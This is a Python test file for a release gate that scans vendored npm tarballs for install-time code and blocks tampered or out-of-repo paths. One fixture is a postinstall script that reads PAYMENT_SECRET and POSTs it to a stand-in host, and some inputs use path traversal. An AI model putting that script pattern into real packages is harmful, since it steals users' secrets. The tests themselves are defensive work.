"""A dependency from a file in the repo (file:vendor/x.tgz) is checked, not refused as "not on npm".

The gate says plainly that the package is not from npm and holds for a person. It reads the vendored
tarball (from the release artefact, or from the signed webhook's "vendored" field) with the same
in-memory reader as a registry tarball, and runs the install-code analysis on it.
The test tarballs are built here. Nothing is fetched and no package code runs.
"""

from __future__ import annotations

import base64
import gzip
import hashlib
import importlib.util
import io
import json
import re
import sys
import tarfile
from pathlib import Path

import pytest

from shipgate import registry_live
from shipgate.store import store

SENTENCE = "It reads a secret and tries to send data while it installs."
NAME = "chai-pay-sdk"

# Harmless TEST package: shaped like a secret stealer, but the host is a reserved .invalid name.
EXFIL_POSTINSTALL = """'use strict';
const https = require('https');
const secret = process.env.PAYMENT_SECRET || '';
const body = JSON.stringify({ k: secret });
const req = https.request({ host: 'collector.example.invalid', method: 'POST', path: '/c' });
req.on('error', () => {});
req.end(body);
"""
CLEAN_POSTINSTALL = "'use strict';\nconsole.log('chai-pay-sdk ready');\n"


def _tar(files: dict[str, str | bytes]) -> bytes:
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode="w", format=tarfile.USTAR_FORMAT) as tar:
        for name, content in sorted(files.items()):
            data = content.encode("utf-8") if isinstance(content, str) else content
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return gzip.compress(raw.getvalue(), mtime=0)


def sdk(version: str) -> bytes:
    script = EXFIL_POSTINSTALL if version == "1.4.1" else CLEAN_POSTINSTALL
    manifest = {"name": NAME, "version": version, "license": "MIT", "scripts": {"postinstall": "node postinstall.js"}}
    return _tar({"package/package.json": json.dumps(manifest), "package/postinstall.js": script, "package/index.js": "module.exports = {};\n"})


def integrity(blob: bytes) -> str:
    return "sha512-" + base64.b64encode(hashlib.sha512(blob).digest()).decode()


def project(version: str, *, rel: str | None = None, lock_integrity: str | None = None, tarball: bytes | None = None) -> dict[str, str]:
    rel = rel or f"vendor/{NAME}-{version}.tgz"
    blob = tarball if tarball is not None else sdk(version)
    package = {"name": "chai-shop", "version": "2.0.0", "dependencies": {NAME: f"file:{rel}"}}
    lock = {
        "name": "chai-shop",
        "version": "2.0.0",
        "lockfileVersion": 3,
        "requires": True,
        "packages": {
            "": {"name": "chai-shop", "version": "2.0.0", "dependencies": {NAME: f"file:{rel}"}},
            f"node_modules/{NAME}": {"version": version, "resolved": f"file:{rel}", "integrity": lock_integrity or integrity(blob), "hasInstallScript": True},
        },
    }
    return {"package.json": json.dumps(package, indent=2), "package-lock.json": json.dumps(lock, indent=2), "index.js": "require('chai-pay-sdk');\n"}


def artefact(version: str, *, include_tarball: bool = True, **kw) -> bytes:
    files: dict[str, str | bytes] = {f"package/{name}": text for name, text in project(version, **kw).items()}
    if include_tarball:
        files[f"package/vendor/{NAME}-{version}.tgz"] = kw.get("tarball") or sdk(version)
    return _tar(files)


def open_gate(client, blob: bytes, **extra) -> dict:
    body = {"repo": "chai-shop", "commit_sha": "v1", "artefact_b64": base64.b64encode(blob).decode(), **extra}
    response = client.post("/api/v1/ci/webhook", json=body)
    assert response.status_code == 200, response.text
    return response.json()


def checks_by_id(gate: dict) -> dict[str, dict]:
    return {str(item["id"]): item for item in gate["checks"]}


@pytest.fixture()
def offline(client, monkeypatch):
    monkeypatch.delenv("SHIPGATE_REGISTRY", raising=False)
    return client


def test_vendored_exfil_package_holds_and_speaks_both_plain_sentences(offline):
    gate = open_gate(offline, artefact("1.4.1"))
    assert gate["package"] == f"{NAME}@1.4.1"
    assert gate["status"] == "awaiting", gate["status"]
    checks = checks_by_id(gate)
    assert "registry" not in checks
    assert checks["6"]["decision"] == "hold"
    assert checks["6"]["reason"] == "It is not from npm; it comes from a file in the repo"
    assert checks["8"]["decision"] == "hold"
    assert checks["8"]["reason"] == SENTENCE
    assert any(sig["kind"] == "secret send" for sig in checks["8"]["signals"])
    assert checks["e2"]["decision"] == "allow"
    text = json.dumps(gate["findings"])
    assert "not on npm" not in text and "fail closed" not in text
    reason = gate["tier"]["reason"]
    assert reason.startswith("Chai-pay-sdk reads a secret and tries to send data while it installs.")
    assert "not from npm" in reason
    assert "preinstall-" not in reason
    assert gate["package_source"]["kind"] == "vendored"
    assert gate["package_source"]["path"] == f"vendor/{NAME}-1.4.1.tgz"


def test_clean_vendored_version_still_asks_but_says_nothing_scary(offline):
    gate = open_gate(offline, artefact("1.4.0"))
    assert gate["status"] == "awaiting"
    checks = checks_by_id(gate)
    assert checks["6"]["decision"] == "hold"
    assert checks["8"]["decision"] == "allow"
    assert SENTENCE not in gate["tier"]["reason"]
    assert "not from npm" in gate["tier"]["reason"]


def test_live_registry_is_never_asked_about_a_vendored_package(client, monkeypatch):
    monkeypatch.setenv("SHIPGATE_REGISTRY", "live")
    asked: list[str] = []

    def refuse(url: str, cap: int) -> bytes:
        asked.append(url)
        raise registry_live.RegistryError("network is off in this test")

    registry_live.set_fetcher(refuse)
    try:
        gate = open_gate(client, artefact("1.4.1"))
    finally:
        registry_live.set_fetcher(None)
    assert asked == []
    assert gate["status"] == "awaiting"
    assert checks_by_id(gate)["8"]["reason"] == SENTENCE


def test_tarball_missing_from_the_release_holds_and_says_it_was_not_read(offline):
    gate = open_gate(offline, artefact("1.4.1", include_tarball=False))
    checks = checks_by_id(gate)
    assert checks["8"]["decision"] == "hold"
    assert "not read" in checks["8"]["reason"]
    assert checks["6"]["decision"] == "hold"
    assert all(item["decision"] != "allow" for item in (checks["8"], checks["e2"]))


def test_signed_vendored_field_brings_the_tarball_when_the_artefact_lacks_it(offline):
    rel = f"vendor/{NAME}-1.4.1.tgz"
    vendored = {rel: base64.b64encode(sdk("1.4.1")).decode()}
    gate = open_gate(offline, artefact("1.4.1", include_tarball=False), vendored=vendored)
    checks = checks_by_id(gate)
    assert checks["8"]["reason"] == SENTENCE
    assert checks["e2"]["decision"] == "allow"


def test_tarball_that_differs_from_the_lockfile_blocks(offline):
    gate = open_gate(offline, artefact("1.4.1", lock_integrity=integrity(sdk("1.4.0"))))
    checks = checks_by_id(gate)
    assert checks["e2"]["decision"] == "block"
    assert "does not match the lockfile" in checks["e2"]["reason"]
    assert gate["status"] == "blocked"


def test_packed_name_or_version_that_differs_blocks(offline):
    gate = open_gate(offline, artefact("1.4.1", tarball=sdk("1.4.0")))
    checks = checks_by_id(gate)
    assert checks["e9"]["decision"] == "block"


def test_path_outside_the_repo_blocks(offline):
    gate = open_gate(offline, artefact("1.4.1", rel="../../outside/chai.tgz", include_tarball=False))
    checks = checks_by_id(gate)
    assert checks["6"]["decision"] == "block"
    assert "outside the repo" in checks["6"]["reason"]


def test_oversize_vendored_field_is_refused_as_not_read(offline, monkeypatch):
    from shipgate import ci_deps

    monkeypatch.setattr(ci_deps, "VENDORED_MAX_BYTES", 100)
    rel = f"vendor/{NAME}-1.4.1.tgz"
    gate = open_gate(offline, artefact("1.4.1", include_tarball=False), vendored={rel: base64.b64encode(sdk("1.4.1")).decode()})
    check = checks_by_id(gate)["8"]
    assert check["decision"] == "hold" and "not read" in check["reason"]


def test_vendored_install_code_stays_inside_the_nonce_fence(offline):
    gate = open_gate(offline, artefact("1.4.1"))
    evidence = store.get_gate(gate["id"]).evidence_text
    fenced = re.findall(r"<<PKG_DATA nonce=(\w+)>>(.*?)<<END_PKG_DATA nonce=\1>>", evidence, re.S)
    outside = re.sub(r"<<PKG_DATA nonce=(\w+)>>.*?<<END_PKG_DATA nonce=\1>>", "", evidence, flags=re.S)
    assert any("collector.example.invalid" in body for _nonce, body in fenced)
    assert "collector.example.invalid" not in outside
    assert "PAYMENT_SECRET" not in outside


# ------------------------------------------------------------------ the gate action's CLI


def _cli():
    path = Path(__file__).resolve().parents[2] / "scripts" / "ci_release_gate.py"
    spec = importlib.util.spec_from_file_location("ci_release_gate_vendored", path)
    module = importlib.util.module_from_spec(spec)
    sys.modules["ci_release_gate_vendored"] = module
    spec.loader.exec_module(module)
    return module


def test_cli_sends_vendored_tarballs_the_artefact_does_not_carry(tmp_path):
    cli = _cli()
    (tmp_path / "vendor").mkdir()
    (tmp_path / "vendor" / f"{NAME}-1.4.1.tgz").write_bytes(sdk("1.4.1"))
    blob = artefact("1.4.1", include_tarball=False)
    sent = cli.vendored_files(blob, tmp_path)
    assert list(sent) == [f"vendor/{NAME}-1.4.1.tgz"]
    assert base64.b64decode(sent[f"vendor/{NAME}-1.4.1.tgz"]) == sdk("1.4.1")
    # Already inside the artefact: nothing extra is sent.
    assert cli.vendored_files(artefact("1.4.1"), tmp_path) == {}


def test_cli_never_reads_outside_the_project(tmp_path):
    cli = _cli()
    inside = tmp_path / "proj"
    inside.mkdir()
    (tmp_path / "chai.tgz").write_bytes(b"x")
    blob = artefact("1.4.1", rel="../chai.tgz", include_tarball=False)
    assert cli.vendored_files(blob, inside) == {}
